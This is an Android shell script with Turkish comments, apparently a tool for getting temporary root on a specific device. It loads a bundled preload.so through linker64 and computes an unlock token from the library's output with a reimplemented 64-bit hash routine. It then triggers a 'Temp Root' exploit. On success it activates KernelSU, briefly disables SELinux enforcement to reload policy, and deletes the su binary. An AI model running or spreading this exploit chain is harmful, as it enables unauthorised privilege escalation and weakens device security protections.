#!/system/bin/sh
# Positive Tool Dost version V1.2 (PURNA-BORNO) -- on-device sh + awk port of PositiveTool.py
# Shizuku / adb shell (shell uid) yetkisiyle calistirilir:
#   sh PositiveTool.sh                          (temiz /data/local/tmp altina kopyalama)
#   sh PositiveTool.sh --token <16 hex PURNA>   (sadece token hesaplama)
#   sh PositiveTool.sh --selftest               (token motoru dogrulama)
#   sh PositiveTool.sh --debug <16 hex PURNA>   (adim adim token hesabi)
# preload.so script ile AYNI klasorde olmalidir (otomatik /data/local/tmp/ kopyalanir)
# veya daha once /data/local/tmp/preload.so olarak gonderilmis olabilir.
#
# NOT: 64-bit aritmetik ANALITIC OLARAK /system/bin/awk (toybox) ile yapilir.
# Bu cihazdaki toybox sh, $(( )) icinde 64-bit degerleri dogru uretmiyor
# (32-bit'lestirip ust yarimi alt yarimin kopyasi yapiyor). awk ise numbers
# icin double kullanir ve 2^53' e kadar olan tamsayilar TAMDIR; 16-bit parse
# cemli hesaplar 2^35 civarinda kalir, tamamen guvenlidir.

TOOL='Positive Tool Dost version V1.2 (PURNA-BORNO)'
PRELOAD_REMOTE='/data/local/tmp/preload.so'

SCRIPT_DIR=$(cd "$(dirname "$0")" 2>/dev/null && pwd)

# ---- awk token motoru -----------------------------------------------------
AWKPROG='
BEGIN {
  # SEED=0x023885424d0c4883, C=0x9e3779b97f4a7c15, K2=0xff51afd7ed558ccd,
  # XOR=0xe52fb86409de73ab -- 16-bit parcalar (LSB once), ondalik.
  S0=18563; S1=19724; S2=34114; S3=568
  C0=31765; C1=32586; C2=31161; C3=40503
  K0=36045; K1=60757; K2=45015; K3=65361
  X0=29611; X1=2526;  X2=47204; X3=58671
  KEY[1]=75; KEY[2]=145; KEY[3]=62; KEY[4]=242
  KEY[5]=138; KEY[6]=93; KEY[7]=22

  h[0]=xor16(S0, byteat(HEX,1)); h[1]=S1; h[2]=S2; h[3]=S3
  if (DEBUG) dump("h_init")
  rol13()
  if (DEBUG) dump("rol13_init")
  muldig(C0,C1,C2,C3)
  if (DEBUG) dump("mul1")
  for (i=1; i<=7; i++) {
    b = byteat(HEX, i+1)
    x = xor16(b, KEY[i])
    if (DEBUG) printf("i=%d b=%d x=%d ift=%d\n", i, b, x, 8*i)
    xorbyte(x, 8*i)
    if (DEBUG) { printf("  after_xor "); dump0() }
    rol13()
    if (DEBUG) { printf("  rol13 "); dump0() }
    muldig(C0,C1,C2,C3)
    if (DEBUG) { printf("  mul "); dump0() }
  }
  h[0]=xor16(h[0],X0); h[1]=xor16(h[1],X1); h[2]=xor16(h[2],X2); h[3]=xor16(h[3],X3)
  if (DEBUG) dump("xorconst")
  lsr33xor()
  if (DEBUG) dump("lsr33a")
  muldig(K0,K1,K2,K3)
  if (DEBUG) dump("mulk2")
  lsr33xor()
  if (DEBUG) dump("lsr33b")
  printf("%d %d %d %d %d %d %d %d\n",
    byteof(0),byteof(1),byteof(2),byteof(3),
    byteof(4),byteof(5),byteof(6),byteof(7))
}

function nib(c,   n) {
  n = index("0123456789abcdef", c)
  if (n == 0) n = index("0123456789ABCDEF", c)
  return n - 1
}

function byteat(hexstr, off,   c1,c2) {
  c1 = substr(hexstr, 2*off-1, 1)
  c2 = substr(hexstr, 2*off, 1)
  return nib(c1)*16 + nib(c2)
}

function xor16(a, b,   i,res,p,ba,bb) {
  res = 0; p = 1
  for (i=0; i<16; i++) {
    ba = int(a/p) % 2
    bb = int(b/p) % 2
    if (ba != bb) res += p
    p *= 2
  }
  return res
}

function rol13(   d0,d1,d2,d3) {
  d0 = h[0]; d1 = h[1]; d2 = h[2]; d3 = h[3]
  h[0] = int(d3/8) + ((d0 % 8) * 8192)
  h[1] = int(d0/8) + ((d1 % 8) * 8192)
  h[2] = int(d1/8) + ((d2 % 8) * 8192)
  h[3] = int(d2/8) + ((d3 % 8) * 8192)
}

function muldig(c0,c1,c2,c3,   d0,d1,d2,d3,t0,t1,t2,t3,cr) {
  d0 = h[0]; d1 = h[1]; d2 = h[2]; d3 = h[3]
  t0 = d0*c0; cr = int(t0/65536); h[0] = t0 % 65536
  t1 = d0*c1 + d1*c0 + cr; cr = int(t1/65536); h[1] = t1 % 65536
  t2 = d0*c2 + d1*c1 + d2*c0 + cr; cr = int(t2/65536); h[2] = t2 % 65536
  t3 = d0*c3 + d1*c2 + d2*c1 + d3*c0 + cr; h[3] = t3 % 65536
}

# x = (byte ^ key), sh = 8*i (hep 8 in kati), tek dilime denk gelir
function xorbyte(x, sh,   idx,off) {
  idx = int(sh/16)
  off = sh % 16
  if (off == 8) h[idx] = xor16(h[idx], x*256)
  else h[idx] = xor16(h[idx], x)
}

function lsr33xor(   d2,d3,s0,s1) {
  d2 = h[2]; d3 = h[3]
  s0 = (int(d2/2) % 32768) + ((d3 % 2) * 32768)
  s1 = int(d3/2) % 32768
  h[0] = xor16(h[0], s0)
  h[1] = xor16(h[1], s1)
}

function byteof(pos,   d) {
  d = h[int(pos/2)]
  if (pos % 2 == 0) return d % 256
  return int(d/256) % 256
}

function dump(name,   j) {
  printf("%s: ", name)
  for (j=0; j<8; j++) printf("%d ", byteof(j))
  printf("\n")
}

function dump0() {
  printf("%d %d %d %d %d %d %d %d\n",
    byteof(0),byteof(1),byteof(2),byteof(3),
    byteof(4),byteof(5),byteof(6),byteof(7))
}
'

# ---- yedek: pure-sh motor (raz 64-bit aritmetik saglam olan kabuklar icin) ---
getkey() {
  case "$1" in
    1) echo 0xc7 ;; 2) echo 0x4b ;; 3) echo 0x91 ;; 4) echo 0x3e ;;
    5) echo 0xf2 ;; 6) echo 0x8a ;; 7) echo 0x5d ;; 8) echo 0x16 ;;
  esac
}

bhex() {
  s=$1
  i=$2
  echo $((0x$(echo "$s" | cut -c"$((2*i-1))-$((2*i))")))
}

rol13() {
  v=$1
  d0=$(($v&0xffff)); d1=$((($v>>16)&0xffff))
  d2=$((($v>>32)&0xffff)); d3=$((($v>>48)&0xffff))
  echo $(((d3>>3)|(d0<<13)|(d1<<29)|(d2<<45)|((d3&7)<<61)))
}

mul_c() {
  v=$1
  d0=$(($v&0xffff)); d1=$((($v>>16)&0xffff))
  d2=$((($v>>32)&0xffff)); d3=$((($v>>48)&0xffff))
  t0=$((d0*0x7c15)); r0=$((t0&0xffff)); carry=$((t0>>16))
  t1=$((d0*0x7f4a+d1*0x7c15+carry)); r1=$((t1&0xffff)); carry=$((t1>>16))
  t2=$((d0*0x79b9+d1*0x7f4a+d2*0x7c15+carry)); r2=$((t2&0xffff)); carry=$((t2>>16))
  t3=$((d0*0x9e37+d1*0x79b9+d2*0x7f4a+d3*0x7c15+carry)); r3=$((t3&0xffff))
  echo $((r0|(r1<<16)|(r2<<32)|(r3<<48)))
}

mul_k2() {
  v=$1
  d0=$(($v&0xffff)); d1=$((($v>>16)&0xffff))
  d2=$((($v>>32)&0xffff)); d3=$((($v>>48)&0xffff))
  t0=$((d0*0x8ccd)); r0=$((t0&0xffff)); carry=$((t0>>16))
  t1=$((d0*0xed55+d1*0x8ccd+carry)); r1=$((t1&0xffff)); carry=$((t1>>16))
  t2=$((d0*0xafd7+d1*0xed55+d2*0x8ccd+carry)); r2=$((t2&0xffff)); carry=$((t2>>16))
  t3=$((d0*0xff51+d1*0xafd7+d2*0xed55+d3*0x8ccd+carry)); r3=$((t3&0xffff))
  echo $((r0|(r1<<16)|(r2<<32)|(r3<<48)))
}

lsr33() {
  v=$1
  d1=$((($v>>16)&0xffff)); d2=$((($v>>32)&0xffff)); d3=$((($v>>48)&0xffff))
  m0=$((((d2>>1)&0x7fff)|((d3&1)<<15)))
  m1=$(((d3>>1)&0x7fff))
  echo $((m0|(m1<<16)))
}

xor_keyed_byte() {
  hh=$1; ii=$2; bb=$3
  k=$(getkey "$ii")
  hv=$(((bb^k)<<(8*(ii-1))))
  echo $((hh^hv))
}

borno_token_sh() {
  hex=$1
  b0=$(bhex "$hex" 1)
  h=$(((0x4883^b0) | (0x4d0c<<16) | (0x8542<<32) | (0x0238<<48)))
  h=$(rol13 "$h")
  h=$(mul_c "$h")
  i=2
  while [ "$i" -le 8 ]; do
    b=$(bhex "$hex" "$i")
    h=$(xor_keyed_byte "$h" "$i" "$b")
    h=$(rol13 "$h")
    h=$(mul_c "$h")
    i=$((i+1))
  done
  h=$((((h&0xffff)^0x73ab) | (((h>>16)&0xffff)^0x09de)<<16 | (((h>>32)&0xffff)^0xb864)<<32 | (((h>>48)&0xffff)^0xe52f)<<48))
  h=$((h^$(lsr33 "$h")))
  h=$(mul_k2 "$h")
  h=$((h^$(lsr33 "$h")))
  printf '%s%02x%02x%02x%02x%02x%02x%02x%02x' \
    "$hex" \
    $(((h>>0)&0xff)) $(((h>>8)&0xff)) $(((h>>16)&0xff)) $(((h>>24)&0xff)) \
    $(((h>>32)&0xff)) $(((h>>40)&0xff)) $(((h>>48)&0xff)) $(((h>>56)&0xff))
}

# ---- birlesik motor: awk birincil, sh yedek ----
borno_token() {
  hex=$1
  if command -v awk >/dev/null 2>&1; then
    bytes=$(awk -v HEX="$hex" "$AWKPROG" 2>/dev/null)
    set -- $bytes
    if [ $# -eq 8 ]; then
      printf '%s%02x%02x%02x%02x%02x%02x%02x%02x' \
        "$hex" "$1" "$2" "$3" "$4" "$5" "$6" "$7" "$8"
      return 0
    fi
  fi
  borno_token_sh "$hex"
}

borno_token_debug() {
  hex=$1
  if command -v awk >/dev/null 2>&1; then
    echo "[dbg] purna=$hex"
    awk -v HEX="$hex" -v DEBUG=1 "$AWKPROG"
    return 0
  fi
  echo '[dbg] awk yok, sh motoru ile hesaplaniyor'
  borno_token_sh "$hex"
}

check_purna() {
  case "$1" in
    *[!0-9a-fA-F]*|'') return 1 ;;
  esac
  [ ${#1} -ne 16 ] && return 1
  return 0
}

setup_preload() {
  [ -f "$PRELOAD_REMOTE" ] && return 0
  for cand in "$SCRIPT_DIR/preload.so" "$PWD/preload.so" /sdcard/preload.so; do
    [ -f "$cand" ] || continue
    echo "[*] $cand -> $PRELOAD_REMOTE kopyalaniyor..."
    if cp "$cand" "$PRELOAD_REMOTE" 2>/dev/null && chmod 755 "$PRELOAD_REMOTE"; then
      return 0
    fi
  done
  echo "[!] $PRELOAD_REMOTE bulunamadi ve /data/local/tmp/ altina yazilamadi"
  echo '[!] preload.so script ile ayni klasore koyun veya su klasorlerden birine:'
  echo "    /sdcard/preload.so, $SCRIPT_DIR/preload.so, \$PWD/preload.so"
  return 1
}

main() {
  if [ "$1" = "--debug" ]; then
    p="$2"
    if ! check_purna "$p"; then
      echo '[!] 16 hex karakterli bir PURNA degeri verin' >&2
      exit 1
    fi
    borno_token_debug "$p"
    exit 0
  fi

  if [ "$1" = "--selftest" ]; then
    t=$(borno_token '0000000000000000')
    if [ "$t" = "00000000000000002dc4033acc80e91f" ]; then
      echo '[+] selftest PASS'
      exit 0
    fi
    echo "[!] selftest FAIL: got $t"
    exit 1
  fi

  if [ "$1" = "--token" ]; then
    p="$2"
    if ! check_purna "$p"; then
      echo '[!] 16 hex karakterli bir PURNA degeri verin' >&2
      exit 1
    fi
    borno_token "$p"
    echo
    exit 0
  fi

  echo '========================================================'
  echo ' ' "$TOOL"
  echo '========================================================'

  echo "[*] $(id)"
  echo "[*] $(getprop ro.product.model) / $(getprop ro.build.version.release)"

  if ! setup_preload; then
    exit 1
  fi

  svc power stayon usb
  wm dismiss-keyguard

  echo '[*] PURNA calistiriliyor...'
  purna=$(/system/bin/linker64 "$PRELOAD_REMOTE" --purna 2>/dev/null)
  echo "    purna: $purna"
  if ! check_purna "$purna"; then
    echo '[!] purna ciktisi gecersiz'
    exit 1
  fi

  token=$(borno_token "$purna")
  echo '[*] hesaplanan BORNO token:' "$token"

  sleep 0.2
  cat /proc/uptime

  echo '[*] BORNO calistiriliyor...'
  out=$(/system/bin/linker64 "$PRELOAD_REMOTE" --borno "$token" 2>/dev/null)
  echo '   ' "$out"

  case "$out" in
    *Temp*Root*Success*)
      echo '[+] Temp Root basarili!'
      echo "[*] su kontrol: $(su -v)"
      echo "[*] root test : $(su -c id)"

      echo '[*] Kernelsu (ksud) aktive ediliyor...'
      out=$(su -c '/data/app/*/me.weishu.kernelsu*/lib/arm64/libksud.so late-load --allow-shell --package-name me.weishu.kernelsu' 2>/dev/null)
      echo '   ' "$out"

      echo '[*] SELinux policy yuklenerek network sorunu duzeltiliyor...'
      out=$(su -c 'setenforce 0 && load_policy /sys/fs/selinux/policy && setenforce 1' 2>/dev/null)
      echo '   ' "$out"

      echo '[*] Clean su file...'
      out=$(su -c 'rm -rf /system/xbin/su')
      echo '   ' "$out"

      svc power stayon false
      ;;
    *)
      echo '[!] exploit basarisiz'
      exit 1
      ;;
  esac
}

main "$@"